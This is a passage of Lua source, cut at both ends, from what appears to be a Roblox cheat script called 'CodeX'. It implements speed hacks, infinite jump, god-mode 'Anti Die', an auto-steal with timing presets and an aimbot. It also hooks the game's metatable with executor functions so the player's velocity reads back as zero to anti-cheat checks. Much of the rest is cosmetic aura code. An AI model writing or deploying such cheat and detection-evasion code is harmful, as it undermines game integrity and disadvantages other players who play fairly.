            div2.BackgroundColor3=thm.accent; cardStroke.Color=thm.accent
            local sequence=bannerShineSequence(thm)
            titleShine.Color=sequence;discordShine.Color=sequence;speedShine.Color=sequence
        end)
    end}
    table.insert(_themeExtRefs,bannerThemeRef)
    task.spawn(function()
        while bb and bb.Parent do
            local now=tick()
            local sequence=_gAccentGrad(now)
            local sweep=math.sin(now*.65)*.55
            titleShine.Color=sequence;discordShine.Color=sequence;speedShine.Color=sequence
            titleShine.Offset=Vector2.new(sweep,0)
            discordShine.Offset=Vector2.new(sweep,0)
            speedShine.Offset=Vector2.new(sweep,0)
            task.wait(.05)
        end
    end)
    local bannerConn
    bannerConn=RunService.Heartbeat:Connect(function()
        if not bb.Parent then bannerConn:Disconnect(); return end
        local thm=THEME_DEFS[_G.__CODEXCC_THEME_NAME or currentColorTheme]
        if thm then
            bannerTitle.TextColor3=thm.accent; discordLabel.TextColor3=thm.accent
            speedLabel.TextColor3=thm.accent; div1.BackgroundColor3=thm.accent
            div2.BackgroundColor3=thm.accent; cardStroke.Color=thm.accent
        end
        local root=LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
        if root then
            local v=root.AssemblyLinearVelocity
            local velocitySpeed=Vector3.new(v.X,0,v.Z).Magnitude
            local engineSpeed=getCodeXDisplayedSpeed and getCodeXDisplayedSpeed() or velocitySpeed
            local shownSpeed=carrySpeedActive and measuredCarrySpeed>0.1 and measuredCarrySpeed or engineSpeed
            speedLabel.Text=string.format("SPD  %.1f studs/s",shownSpeed)
        end
    end)
    bb.Destroying:Connect(function()
        pcall(function() bannerConn:Disconnect() end)
        local index=table.find(_themeExtRefs,bannerThemeRef)
        if index then table.remove(_themeExtRefs,index) end
    end)
end

local function refreshSpeedIndicatorTheme()
    local theme=THEME_DEFS[_G.__CODEXCC_THEME_NAME or currentColorTheme]
    local char=LP.Character; local head=char and char:FindFirstChild("Head")
    local bb=head and head:FindFirstChild("MoveeSpeedBB")
    if not theme or not bb then return end
    for _,obj in ipairs(bb:GetDescendants()) do
        pcall(function()
            if obj:IsA("TextLabel") or obj:IsA("TextButton") then obj.TextColor3=theme.accent end
            if obj:IsA("UIStroke") then obj.Color=theme.accent end
        end)
    end
end

local function getActiveMoveSpeed()
    if carrySpeedActive then return carryDisplayValue() end
    return tonumber(NS) or 60
end

local function getAutoPathSpeed()
    return getActiveMoveSpeed()
end

do 
local _autoSwitchWasSteal=false
updateAutoSwitchSpeed=function()
    -- Auto Carry owns carrySpeedActive while enabled. Do not let the older
    -- WalkSpeed heuristic immediately overwrite the enemy-base result.
    if not autoSwitchSpeedEnabled or _GACC.autoCarrySpeedEnabled then return end
    local char=LP.Character;if not char then return end
    local h=char:FindFirstChildOfClass("Humanoid");if not h then return end
    local isStealSpeed=h.WalkSpeed<25
    if isStealSpeed==_autoSwitchWasSteal then return end
    _autoSwitchWasSteal=isStealSpeed
    if isStealSpeed then carrySpeedActive = true else carrySpeedActive = false end
    if refreshSpeedModeLabel then refreshSpeedModeLabel() end
    if mobBtnRefs.carrySpeed then mobBtnRefs.carrySpeed(carrySpeedActive) end
end
RunService.Heartbeat:Connect(updateAutoSwitchSpeed)
end 

local function startHoldInfJump()
    if holdInfJumpConn then holdInfJumpConn:Disconnect() end
    holdInfJumpConn=RunService.Heartbeat:Connect(function()
        if not infJumpEnabled then return end
        local char=LP.Character;if not char then return end
        local root=char:FindFirstChild("HumanoidRootPart");local hum=char:FindFirstChildOfClass("Humanoid");if not root or not hum then return end
        local isJumpHeld=UIS:IsKeyDown(Enum.KeyCode.Space) or (hum.Jump==true)
        if isJumpHeld and root.Velocity.Y<35 then root.Velocity=Vector3.new(root.Velocity.X,55,root.Velocity.Z) end
        if root.Velocity.Y<-120 then root.Velocity=Vector3.new(root.Velocity.X,-120,root.Velocity.Z) end
    end)
end

local function stopHoldInfJump() if holdInfJumpConn then holdInfJumpConn:Disconnect();holdInfJumpConn=nil end end

local cursedResetCooldown=false
cursedInstaReset=function()
    if cursedResetCooldown then return end
    cursedResetCooldown=true

    local char=LP.Character
    if not char then
        cursedResetCooldown=false
        return
    end

    local hum=char:FindFirstChildOfClass("Humanoid")
    local hrp=char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("UpperTorso")
    if not hrp then
        cursedResetCooldown=false
        return
    end

    local cam=Workspace.CurrentCamera
    if cam then
        cam.CameraType=Enum.CameraType.Scriptable
        cam.CFrame=CFrame.new(-337.938599,-0.585044861,106.739204,0.133411571,-0.379638135,0.915465117,0,0.923722506,0.383062422,-0.991060734,-0.0511049591,0.123235278)
        cam.Focus=CFrame.new(-349.381927,-5.37332535,105.198761,1,0,0,0,1,0,0,0,1)
        task.delay(0.1,function()
            if cam then
                cam.CameraType=Enum.CameraType.Custom
                cam.CameraSubject=hum
            end
        end)
    end

    if hum then
        hum.BreakJointsOnDeath=true
        hum.PlatformStand=true
        hum:ChangeState(Enum.HumanoidStateType.Physics)
    end

    hrp.AssemblyAngularVelocity=Vector3.new(0,0,0)
    hrp.AssemblyLinearVelocity=Vector3.new(0,1000000,0)

    task.delay(0.5,function()
        cursedResetCooldown=false
    end)
    refreshSpeedIndicatorTheme()
    task.delay(0.6,refreshSpeedIndicatorTheme)
end

KB={DropBrainrot={kb=nil,gp=nil},AutoLeft={kb=nil,gp=nil},AutoRight={kb=nil,gp=nil},AutoBat={kb=nil,gp=nil},TPFloor={kb=nil,gp=nil},InstaReset={kb=nil,gp=nil},GuiHide={kb=nil,gp=nil},SpeedToggle={kb=nil,gp=nil},LaggerToggle={kb=nil,gp=nil}}
AP_L1,AP_L2=Vector3.new(-476.47,-6.28,92.73),Vector3.new(-483.12,-4.95,94.81)
AP_R1,AP_R2=Vector3.new(-476.16,-6.52,25.62),Vector3.new(-483.06,-5.03,25.48)
-- Normal, Semi, and Semi Insta keep separate mode settings.  Semi Insta uses
-- the supplied file's full auto-steal flow and its preset stop percentages.
local V3_HOLD_DURATION=1.4
Steal={AutoStealEnabled=false,StealRadius=60,StealDuration=V3_HOLD_DURATION,Data={}}
stealMode="normal"
local STEAL_MODE_CONFIG={
    normal={radius=60,holdMin=V3_HOLD_DURATION,holdMax=V3_HOLD_DURATION,scanRadius=60,fireRadius=60,entryDelay=0,duration=V3_HOLD_DURATION},
    op={radius=9,holdMin=1.3,holdMax=2.6,scanRadius=80,fireRadius=9,entryDelay=0.3,duration=2.6},
    semiInsta={radius=61,holdMin=0,holdMax=0,scanRadius=61,fireRadius=9,entryDelay=0,duration=1.3,preset="73"},
}
local SEMI_INSTA_STEAL_PERCENT={["73"]=0.73,["75"]=0.75,["80"]=0.80,["86"]=0.86,["90"]=0.90}
SemiSteal={State={active=false,startTime=0,inRange=false,phase="idle",label="",progress=0,lastResult="",lastResultTime=0,totalSteals=0,failedSteals=0},CONFIG={HOLD_MIN=1.3,HOLD_MAX=2.6,ENTRY_DELAY=0.3,COOLDOWN=.05,STEAL_RANGE=9,PRIME_RANGE=80}}
local function getStealModeConfig(mode)
    return STEAL_MODE_CONFIG[mode or stealMode] or STEAL_MODE_CONFIG.normal
end
local function syncActiveStealSettings()
    local cfg=getStealModeConfig()
    Steal.StealRadius=cfg.radius
    Steal.StealDuration=cfg.duration or cfg.holdMax
    if stealMode=="op" then
        SemiSteal.CONFIG.HOLD_MIN=cfg.holdMin
        SemiSteal.CONFIG.HOLD_MAX=cfg.holdMax
        SemiSteal.CONFIG.ENTRY_DELAY=cfg.entryDelay
        SemiSteal.CONFIG.STEAL_RANGE=cfg.fireRadius
        SemiSteal.CONFIG.PRIME_RANGE=cfg.scanRadius
    end
    return cfg
end
syncActiveStealSettings()
startSemiAutoSteal,stopSemiAutoSteal=nil,nil
isStealing,stealStartTime=false,nil
semiInstaProgress=0;semiInstaPaused=false
Conns={autoSteal=nil,antiRag=nil,antiFling=nil,batCounter=nil,anchor={}}
MEDUSA_COOLDOWN=25;batCounterDebounce=false
modeValLbl=nil;lastMoveDir=Vector3.new(0,0,0)
MOVE_KEYS={[Enum.KeyCode.W]=true,[Enum.KeyCode.A]=true,[Enum.KeyCode.S]=true,[Enum.KeyCode.D]=true,[Enum.KeyCode.Up]=true,[Enum.KeyCode.Left]=true,[Enum.KeyCode.Down]=true,[Enum.KeyCode.Right]=true}

-- 22s Anti Die: disable the Dead state, recover zero health, and replace the
-- humanoid if Roblox still emits Died.
local AntiDie={enabled=false,healthConn=nil,diedConn=nil,charConn=nil,humanoid=nil,deadStateWasEnabled=nil,breakJointsWas=nil}
local function antiDieDisconnectHumanoid()
    if AntiDie.healthConn then pcall(function() AntiDie.healthConn:Disconnect() end);AntiDie.healthConn=nil end
    if AntiDie.diedConn then pcall(function() AntiDie.diedConn:Disconnect() end);AntiDie.diedConn=nil end
    AntiDie.humanoid=nil
end
local function activateAntiDie(char)
    if not AntiDie.enabled then return end
    char=char or LP.Character
    if not char then return end
    local hum=char:FindFirstChildOfClass("Humanoid") or char:WaitForChild("Humanoid",3)
    if not hum or not AntiDie.enabled then return end
    if AntiDie.humanoid==hum and AntiDie.healthConn and AntiDie.diedConn then return end
    antiDieDisconnectHumanoid()
    AntiDie.humanoid=hum
    pcall(function()
        AntiDie.deadStateWasEnabled=hum:GetStateEnabled(Enum.HumanoidStateType.Dead)
        AntiDie.breakJointsWas=hum.BreakJointsOnDeath
        hum.BreakJointsOnDeath=false
        hum:SetStateEnabled(Enum.HumanoidStateType.Dead,false)
    end)
    AntiDie.healthConn=hum:GetPropertyChangedSignal("Health"):Connect(function()
        if not AntiDie.enabled or not hum.Parent then return end
        if hum.Health<=0 then pcall(function() hum.Health=hum.MaxHealth end) end
    end)
    AntiDie.diedConn=hum.Died:Connect(function()
        if not AntiDie.enabled or not char.Parent then return end
        task.wait()
        if not AntiDie.enabled or not char.Parent then return end
        local newHum=Instance.new("Humanoid")
        newHum.Name="ReplacedHumanoid"
        newHum.BreakJointsOnDeath=false
        newHum:SetStateEnabled(Enum.HumanoidStateType.Dead,false)
        newHum.Parent=char
        if workspace.CurrentCamera then workspace.CurrentCamera.CameraSubject=newHum end
        if hum.Parent then hum:Destroy() end
        if AntiDie.enabled then activateAntiDie(char) end
    end)
end
startAntiDie=function(char)
    antiDieEnabled=true
    AntiDie.enabled=true
    if AntiDie.charConn then pcall(function() AntiDie.charConn:Disconnect() end) end
    AntiDie.charConn=LP.CharacterAdded:Connect(function(newChar)
        if AntiDie.enabled then task.spawn(function() activateAntiDie(newChar) end) end
    end)
    task.spawn(function() activateAntiDie(char or LP.Character) end)
end

-- LinearVelocity speed engine integrated from the supplied speed file.
local speedLinVel,speedLinVelAtt0,speedLinVelChar=nil,nil,nil
local spoofedVelocity=Vector3.zero
local function codeXCheckCaller()
    return type(checkcaller)=="function" and checkcaller() or false
end

local function destroySpeedLinearVelocity()
    if speedLinVel then pcall(speedLinVel.Destroy,speedLinVel) end
    if speedLinVelAtt0 then pcall(speedLinVelAtt0.Destroy,speedLinVelAtt0) end
    speedLinVel,speedLinVelAtt0,speedLinVelChar=nil,nil,nil
end

local function setupSpeedLinearVelocity(char)
    destroySpeedLinearVelocity()
    if not char then return end
    local root=char:FindFirstChild("HumanoidRootPart") or char:WaitForChild("HumanoidRootPart",5)
    if not root then return end
    local att0=Instance.new("Attachment");att0.Name="CodeXSpeedAtt0";att0.Parent=root
    local linear=Instance.new("LinearVelocity")
    linear.Name="CodeXSpeedLinearVelocity"
    linear.Attachment0=att0
    linear.VelocityConstraintMode=Enum.VelocityConstraintMode.Plane
    linear.PrimaryTangentAxis=Vector3.new(1,0,0)
    linear.SecondaryTangentAxis=Vector3.new(0,0,1)
    linear.RelativeTo=Enum.ActuatorRelativeTo.World
    linear.MaxForce=1e6
    linear.PlaneVelocity=Vector2.zero
    linear.Parent=root
    speedLinVel,speedLinVelAtt0,speedLinVelChar=linear,att0,char
end

local function ensureSpeedLinearVelocity()
    local char=LP.Character
    if not char then return false end
    if speedLinVel and speedLinVel.Parent and speedLinVelChar==char then
        if not dropActive then speedLinVel.Enabled=true end
        return true
    end
    setupSpeedLinearVelocity(char)
    return speedLinVel~=nil and speedLinVel.Parent~=nil
end

local function setSpeedLinearVelocity(x,z)
    if speedLinVel and speedLinVel.Parent then
        pcall(function() speedLinVel.PlaneVelocity=Vector2.new(x,z) end)
    end
end

local function clearSpeedLinearVelocity()
    setSpeedLinearVelocity(0,0)
end

local function suspendMovementSpeedForAimbot()
    clearSpeedLinearVelocity()
    if speedLinVel and speedLinVel.Parent then speedLinVel.Enabled=false end
end

local function restoreMovementSpeedAfterAimbot()
    if not autoBatEnabled and not aimbotV2Enabled then
        ensureSpeedLinearVelocity()
        if speedLinVel and speedLinVel.Parent then speedLinVel.Enabled=true end
    end
end

-- Both K7 movement engines use their own dedicated speed fields. They never
-- read Normal, Carry, Lagger, or Lagger Carry movement speed values.
local function getK7BatAimbotSpeed()
    return math.clamp(tonumber(autoBatSpeed) or 58,1,250)
end

local function getK7BypassAimbotSpeed()
    return math.clamp(tonumber(aimbotV2Speed) or 58,1,250)
end

local function applyAimbotCFrameSpeed(root,direction,speed,deltaTime)
    if not root or typeof(direction)~="Vector3" then return end
    local flat=Vector3.new(direction.X,0,direction.Z)
    if flat.Magnitude<=0.001 then return end
    suspendMovementSpeedForAimbot()
    local step=math.clamp(tonumber(speed) or 58,1,250)*math.clamp(tonumber(deltaTime) or 1/60,0,0.05)
    root.CFrame=root.CFrame+flat.Unit*step
end

getCodeXDisplayedSpeed=function()
    if speedLinVel and speedLinVel.Parent and speedLinVel.Enabled then
        return speedLinVel.PlaneVelocity.Magnitude
    end
    return 0
end

local function isSpeedRagdolled(hum)
    if not hum then return true end
    local state=hum:GetState()
    return hum.PlatformStand==true or state==Enum.HumanoidStateType.Physics or state==Enum.HumanoidStateType.Ragdoll
end

pcall(function()
    if not (getrawmetatable and setreadonly and newcclosure) then return end
    local mt=getrawmetatable(game)
    setreadonly(mt,false)
    local oldIndex=mt.__index
    mt.__index=newcclosure(function(self,key)
        if key=="AssemblyLinearVelocity" or key=="Velocity" then
            if typeof(self)=="Instance" and self:IsA("BasePart") and self.Name=="HumanoidRootPart"
                and LP.Character and self:IsDescendantOf(LP.Character)
                and not codeXCheckCaller() then
                return spoofedVelocity
            end
        end
        return oldIndex(self,key)
    end)
    local oldNewIndex=mt.__newindex
    mt.__newindex=newcclosure(function(self,key,value)
        if key=="AssemblyLinearVelocity" or key=="Velocity" then
            if typeof(self)=="Instance" and self:IsA("BasePart") and self.Name=="HumanoidRootPart"
                and LP.Character and self:IsDescendantOf(LP.Character) then
                if codeXCheckCaller() or dropActive or autoLeftEnabled or autoRightEnabled
                    or (typeof(value)=="Vector3" and math.abs(value.Y)>.01) then
                    return oldNewIndex(self,key,value)
                end
                return
            end
        end
        return oldNewIndex(self,key,value)
    end)
    setreadonly(mt,true)
end)

RunService.Heartbeat:Connect(function()
    spoofedVelocity=Vector3.zero
end)

local function activeLinearSpeed()
    if laggerCarryActive then return tonumber(LAGGER_CARRY_SPEED) or 15 end
    if laggerModeEnabled then return tonumber(LAGGER_SPEED) or 30 end
    if carrySpeedActive then return tonumber(CS) or 30 end
    return tonumber(NS) or 60
end

local function applySpeed()
    local char=LP.Character
    if not char then return end
    local hum=char:FindFirstChildOfClass("Humanoid")
    local root=char:FindFirstChild("HumanoidRootPart")
    if not hum or not root or hum.Health<=0 or dropActive then clearSpeedLinearVelocity();return end
    if autoBatEnabled or aimbotV2Enabled then suspendMovementSpeedForAimbot();return end
    if antiRagdollEnabled and antiRagdollMode=="Splat" and workspace:GetServerTimeNow()<ragdollMovementLockUntil then
        lastMoveDir=Vector3.zero
        clearSpeedLinearVelocity()
        return
    end
    if isSpeedRagdolled(hum) then lastMoveDir=Vector3.zero;clearSpeedLinearVelocity();return end
    ensureSpeedLinearVelocity()

    local dir=hum.MoveDirection
    local spd=activeLinearSpeed()
    if dir.Magnitude>0.05 then
        lastMoveDir=dir.Unit
        setSpeedLinearVelocity(lastMoveDir.X*spd,lastMoveDir.Z*spd)
    elseif antiRagdollEnabled and lastMoveDir.Magnitude>0 then
        local anyHeld=false
        for key in pairs(MOVE_KEYS) do
            if UIS:IsKeyDown(key) then anyHeld=true;break end
        end
        if anyHeld then
            setSpeedLinearVelocity(lastMoveDir.X*spd,lastMoveDir.Z*spd)
        else
            clearSpeedLinearVelocity()
        end
    else
        clearSpeedLinearVelocity()
    end
end

LP.CharacterAdded:Connect(function(char)
    task.wait(.5)
    pcall(setupSpeedLinearVelocity,char)
end)

task.defer(function()
    if LP.Character then
        task.wait(.3)
        pcall(setupSpeedLinearVelocity,LP.Character)
    end
end)

if _G.__CODEX_BLUE_BALLS_STOP then pcall(_G.__CODEX_BLUE_BALLS_STOP) end
local function stopBlueBallsAura()
    if blueBallsConnection then
        blueBallsConnection:Disconnect()
        blueBallsConnection=nil
    end
    if blueBallsDeathConnection then
        blueBallsDeathConnection:Disconnect()
        blueBallsDeathConnection=nil
    end
    for _,orb in ipairs(blueBallsOrbs) do
        if orb then pcall(function() orb:Destroy() end) end
    end
    table.clear(blueBallsOrbs)
end
_G.__CODEX_BLUE_BALLS_STOP=stopBlueBallsAura

local function startBlueBallsAura(character)
    stopBlueBallsAura()
    if not blueBallsAuraEnabled then return end
    local char=character or LP.Character
    if not char then return end
    local humanoid=char:FindFirstChildOfClass("Humanoid")
    if humanoid then blueBallsDeathConnection=humanoid.Died:Connect(stopBlueBallsAura) end
    for index=1,6 do
        local orb=Instance.new("Part")
        orb.Name="CodeXWhiteBall"..index
        orb.Size=Vector3.new(.8,.8,.8);orb.Shape=Enum.PartType.Ball
        orb.Color=Color3.fromRGB(255,255,255);orb.Material=Enum.Material.Neon
        orb.CanCollide=false;orb.CanTouch=false;orb.CanQuery=false
        orb.CastShadow=false;orb.Anchored=true
        local light=Instance.new("PointLight",orb)
        light.Color=orb.Color;light.Range=15;light.Brightness=1
        orb.Parent=workspace
        table.insert(blueBallsOrbs,orb)
    end
    blueBallsConnection=RunService.RenderStepped:Connect(function()
        if not blueBallsAuraEnabled or char~=LP.Character then
            stopBlueBallsAura()
            return
        end
        local root=char:FindFirstChild("HumanoidRootPart")
        if not root then return end
        local t=tick()*3
        for index,orb in ipairs(blueBallsOrbs) do
            if orb and orb.Parent then
                local angle=t+(index*(math.pi*2/#blueBallsOrbs))
                orb.Position=root.Position+Vector3.new(math.cos(angle)*5,math.sin(t*.5)*2,math.sin(angle)*5)
            end
        end
    end)
end

local function setBlueBallsAura(on,character)
    blueBallsAuraEnabled=on==true
    if blueBallsAuraEnabled then startBlueBallsAura(character) else stopBlueBallsAura() end
end

if _G.__CODEX_BLACK_BALLS_STOP then pcall(_G.__CODEX_BLACK_BALLS_STOP) end
local function stopBlackBallsAura()
    if blackBallsConnection then
        blackBallsConnection:Disconnect()
        blackBallsConnection=nil
    end
    if blackBallsDeathConnection then
        blackBallsDeathConnection:Disconnect()
        blackBallsDeathConnection=nil
    end
    for _,orb in ipairs(blackBallsOrbs) do
        if orb then pcall(function() orb:Destroy() end) end
    end
    table.clear(blackBallsOrbs)
end
_G.__CODEX_BLACK_BALLS_STOP=stopBlackBallsAura

local function startBlackBallsAura(character)
    stopBlackBallsAura()
    if not blackBallsAuraEnabled then return end
    local char=character or LP.Character
    if not char then return end
    local humanoid=char:FindFirstChildOfClass("Humanoid")
    if humanoid then blackBallsDeathConnection=humanoid.Died:Connect(stopBlackBallsAura) end
    for index=1,6 do
        local orb=Instance.new("Part")
        orb.Name="CodeXBlackBall"..index
        orb.Size=Vector3.new(.8,.8,.8);orb.Shape=Enum.PartType.Ball
        orb.Color=Color3.fromRGB(0,0,0);orb.Material=Enum.Material.Neon
        orb.CanCollide=false;orb.CanTouch=false;orb.CanQuery=false
        orb.CastShadow=false;orb.Anchored=true
        local light=Instance.new("PointLight",orb)
        light.Color=Color3.fromRGB(30,30,30);light.Range=10;light.Brightness=.5
        orb.Parent=workspace
        table.insert(blackBallsOrbs,orb)
    end
    blackBallsConnection=RunService.RenderStepped:Connect(function()
        if not blackBallsAuraEnabled or char~=LP.Character then
            stopBlackBallsAura()
            return
        end
        local root=char:FindFirstChild("HumanoidRootPart")
        if not root then return end
        local t=tick()*3
        for index,orb in ipairs(blackBallsOrbs) do
            if orb and orb.Parent then
                local angle=t+(index*(math.pi*2/#blackBallsOrbs))
                orb.Position=root.Position+Vector3.new(math.cos(angle)*5,math.sin(t*.5)*2,math.sin(angle)*5)
            end
        end
    end)
end

local function setBlackBallsAura(on,character)
    blackBallsAuraEnabled=on==true
    if blackBallsAuraEnabled then startBlackBallsAura(character) else stopBlackBallsAura() end
end

HornAura={
    folders={},
    accessories={},
    styles={
        green={name="Green Flame Horns",assetId="101997935731518",primary=Color3.fromRGB(115,255,45),secondary=Color3.fromRGB(215,255,75),accent=Color3.fromRGB(65,170,35)},
        void={name="Poision Horns",assetId="133532750943584",primary=Color3.fromRGB(125,35,255),secondary=Color3.fromRGB(70,255,65),accent=Color3.fromRGB(55,185,45)},
        pink={name="Pink Flame Horns",assetId="90673790584318",primary=Color3.fromRGB(255,20,165),secondary=Color3.fromRGB(255,105,215),accent=Color3.fromRGB(145,15,95)},
        inferno={name="Red Horns",assetId="116673439736072",primary=Color3.fromRGB(255,70,10),secondary=Color3.fromRGB(255,225,45),accent=Color3.fromRGB(150,25,8)}
    }
}

function HornAura.stop(kind)
    local folder=HornAura.folders[kind]
    if folder then folder:Destroy();HornAura.folders[kind]=nil end
    local accessory=HornAura.accessories[kind]
    if accessory then accessory:Destroy();HornAura.accessories[kind]=nil end
end

function HornAura.addPart(folder,head,name,size,offset,color,material)
    local part=Instance.new("Part")
    part.Name=name;part.Size=size;part.Color=color;part.Material=material or Enum.Material.Metal
    part.Anchored=false;part.CanCollide=false;part.CanTouch=false;part.CanQuery=false
    part.CastShadow=false;part.Massless=true;part.TopSurface=Enum.SurfaceType.Smooth;part.BottomSurface=Enum.SurfaceType.Smooth
    part.CFrame=head.CFrame*offset;part.Parent=folder
    local weld=Instance.new("WeldConstraint",part);weld.Part0=head;weld.Part1=part
    return part
end

function HornAura.addGlow(folder,handle,style)
    local highlight=Instance.new("Highlight")
    highlight.Name="CodeXHornGlow";highlight.Adornee=handle
    highlight.FillColor=style.primary;highlight.FillTransparency=.58
    highlight.OutlineColor=style.secondary;highlight.OutlineTransparency=.05
    highlight.DepthMode=Enum.HighlightDepthMode.AlwaysOnTop;highlight.Parent=folder
    local light=Instance.new("PointLight")
    light.Name="CodeXHornLight";light.Color=style.primary
    light.Range=11;light.Brightness=2.2;light.Shadows=false;light.Parent=handle
    local sparks=Instance.new("ParticleEmitter")
    sparks.Name="CodeXHornGlowParticles";sparks.Texture="rbxasset://textures/particles/sparkles_main.dds"
    sparks.Color=ColorSequence.new(style.primary,style.secondary)
    sparks.Rate=18;sparks.Lifetime=NumberRange.new(.35,.8);sparks.Speed=NumberRange.new(.15,.8)
    sparks.SpreadAngle=Vector2.new(180,180)
    sparks.Size=NumberSequence.new({NumberSequenceKeypoint.new(0,.18),NumberSequenceKeypoint.new(1,0)})
    sparks.LightEmission=1;sparks.Parent=handle
end

function HornAura.start(kind,character)
    HornAura.stop(kind)
    local style=HornAura.styles[kind]
    local char=character or LP.Character
    local head=char and char:FindFirstChild("Head")
    if not style or not head then return end
    if style.assetId then
        local ok,objects=pcall(function()
            return game:GetObjects("rbxassetid://"..style.assetId)
        end)
        local accessory=nil
        if ok and type(objects)=="table" then
            for _,object in ipairs(objects) do
                if object:IsA("Accessory") then
                    accessory=object
                    break
                end
                accessory=object:FindFirstChildWhichIsA("Accessory",true)
                if accessory then accessory.Parent=nil end
                object:Destroy()
                if accessory then break end
            end
        end
        local humanoid=char:FindFirstChildOfClass("Humanoid")
        if accessory and humanoid then
            local sourceHandle=accessory:FindFirstChild("Handle")
            if sourceHandle and sourceHandle:IsA("BasePart") then
                local folder=Instance.new("Folder")
                folder.Name="CodeX"..style.name:gsub("%s","")
                folder.Parent=char
                HornAura.folders[kind]=folder
                local handle=sourceHandle:Clone()
                handle.Name="Handle";handle.Parent=folder
                handle.Anchored=false;handle.CanCollide=false;handle.CanTouch=false;handle.CanQuery=false;handle.Massless=true
                local oldWeld=handle:FindFirstChild("AccessoryWeld")
                if oldWeld then oldWeld:Destroy() end
                local handleAttachment=handle:FindFirstChildWhichIsA("Attachment")
                local bodyAttachment=nil
                if handleAttachment then
                    for _,part in ipairs(char:GetChildren()) do
                        if part:IsA("BasePart") then
                            local candidate=part:FindFirstChild(handleAttachment.Name)
                            if candidate and candidate:IsA("Attachment") then bodyAttachment=candidate break end
                        end
                    end
                end
                local bodyPart=bodyAttachment and bodyAttachment.Parent or head
                local weld=Instance.new("Weld")
                weld.Name="AccessoryWeld";weld.Part0=bodyPart;weld.Part1=handle
                weld.C0=bodyAttachment and bodyAttachment.CFrame or CFrame.new(0,.5,0)
                weld.C1=handleAttachment and handleAttachment.CFrame or CFrame.new()
                weld.Parent=handle
                HornAura.addGlow(folder,handle,style)
                accessory:Destroy()
            end
            if not HornAura.folders[kind] then
                accessory:Destroy()
                warn("[CodeX] Loaded "..style.name.." but could not attach it to this avatar")
            end
        else
            if accessory then accessory:Destroy() end
            warn("[CodeX] Unable to load the "..style.name.." accessory asset "..style.assetId..(ok and "" or ": "..tostring(objects)))
        end
        return
    end
    local folder=Instance.new("Folder")
    folder.Name="CodeX"..kind:gsub("^%l",string.upper).."HornAura";folder.Parent=char
    HornAura.folders[kind]=folder

    for _,side in ipairs({-1,1}) do
        for index=1,5 do
            local rise=(index-1)*.28
            local outward=.65+(index-1)*.18
            local angle=math.rad(side*(20+(index-1)*12))
            HornAura.addPart(folder,head,"HornSegment",Vector3.new(.3,.52,.36),CFrame.new(side*outward,.1+rise,.05)*CFrame.Angles(0,0,angle),Color3.fromRGB(8,8,11),Enum.Material.Metal)
            HornAura.addPart(folder,head,"HornSpike",Vector3.new(.12,.34,.16),CFrame.new(side*(outward+.18),.12+rise,.05)*CFrame.Angles(0,0,angle),index>=4 and style.primary or style.accent,Enum.Material.Neon)
        end
    end

    local energy=HornAura.addPart(folder,head,"CentralEnergy",Vector3.new(.1,.1,.1),CFrame.new(0,1.15,0),style.primary,Enum.Material.Neon)
    energy.Transparency=1
    local flame=Instance.new("ParticleEmitter")
    flame.Name="EnergyFlame";flame.Texture="rbxasset://textures/particles/fire_main.dds"
    flame.Color=ColorSequence.new(style.primary,style.secondary)
    flame.Rate=70;flame.Lifetime=NumberRange.new(.55,1.15);flame.Speed=NumberRange.new(1.2,3)
    flame.Acceleration=Vector3.new(0,3,0);flame.SpreadAngle=Vector2.new(16,16)
    flame.Size=NumberSequence.new({NumberSequenceKeypoint.new(0,1.25),NumberSequenceKeypoint.new(.55,.8),NumberSequenceKeypoint.new(1,0)})
    flame.LightEmission=1;flame.Parent=energy
    local sparks=Instance.new("ParticleEmitter")
    sparks.Name="EnergySparks";sparks.Texture="rbxasset://textures/particles/sparkles_main.dds"
    sparks.Color=ColorSequence.new(style.secondary,style.primary);sparks.Rate=22
    sparks.Lifetime=NumberRange.new(.35,.75);sparks.Speed=NumberRange.new(.5,2.2)
    sparks.SpreadAngle=Vector2.new(28,28);sparks.Size=NumberSequence.new({NumberSequenceKeypoint.new(0,.18),NumberSequenceKeypoint.new(1,0)})
    sparks.LightEmission=1;sparks.Parent=energy
    local light=Instance.new("PointLight")
    light.Name="CodeXHornAuraLight";light.Color=style.primary;light.Range=12;light.Brightness=2;light.Parent=energy
end

function HornAura.set(kind,on,character)
    if kind=="green" then greenHornAuraEnabled=on==true
    elseif kind=="void" then voidHornAuraEnabled=on==true
    elseif kind=="pink" then pinkHornAuraEnabled=on==true
    elseif kind=="inferno" then infernoHornAuraEnabled=on==true end
    if on then HornAura.start(kind,character) else HornAura.stop(kind) end
end

if _G.__CODEX_HORN_VISUALS_STOP then pcall(_G.__CODEX_HORN_VISUALS_STOP) end
_G.__CODEX_HORN_VISUALS_STOP=function()
    for kind in pairs(HornAura.styles) do HornAura.stop(kind) end
end

local codexBatSkinFolderName="CodeXBatSkin"
local codexBatSwingConnection=nil
local function findCodeXBat(character)
    local char=character or LP.Character
    local equipped=char and char:FindFirstChild("Bat")
    if equipped and equipped:IsA("Tool") then return equipped end
    local backpack=LP:FindFirstChildOfClass("Backpack")
    local stored=backpack and backpack:FindFirstChild("Bat")
    if stored and stored:IsA("Tool") then return stored end
end

local function clearCodeXBatSkin(character)
    if codexBatSwingConnection then
        codexBatSwingConnection:Disconnect()
        codexBatSwingConnection=nil
    end
    local bat=findCodeXBat(character)
    if not bat then return end
    local skin=bat:FindFirstChild(codexBatSkinFolderName)
    if skin then skin:Destroy() end
    local handle=bat:FindFirstChild("Handle")
    if handle and handle:IsA("BasePart") then
        local oldSound=handle:FindFirstChild("CodeXBatSwingSound")
        if oldSound then oldSound:Destroy() end
        handle.LocalTransparencyModifier=0
    end
end

local function addCodeXBatTrail(part,colorA,colorB)
    local top=Instance.new("Attachment",part)
    top.Position=Vector3.new(0,part.Size.Y*.5,0)
    local bottom=Instance.new("Attachment",part)
    bottom.Position=Vector3.new(0,-part.Size.Y*.5,0)
    local trail=Instance.new("Trail",part)
    trail.Attachment0=top;trail.Attachment1=bottom
    trail.Color=ColorSequence.new(colorA,colorB)
    trail.Transparency=NumberSequence.new({
        NumberSequenceKeypoint.new(0,.12),
        NumberSequenceKeypoint.new(1,1)
    })
    trail.Lifetime=.22;trail.LightEmission=1
end

local function addCodeXBatParticles(part,colorA,colorB,texture)
    local emitter=Instance.new("ParticleEmitter",part)
    emitter.Color=ColorSequence.new(colorA,colorB)
    emitter.Texture=texture or "rbxasset://textures/particles/sparkles_main.dds"
    emitter.Rate=18;emitter.Lifetime=NumberRange.new(.3,.7)
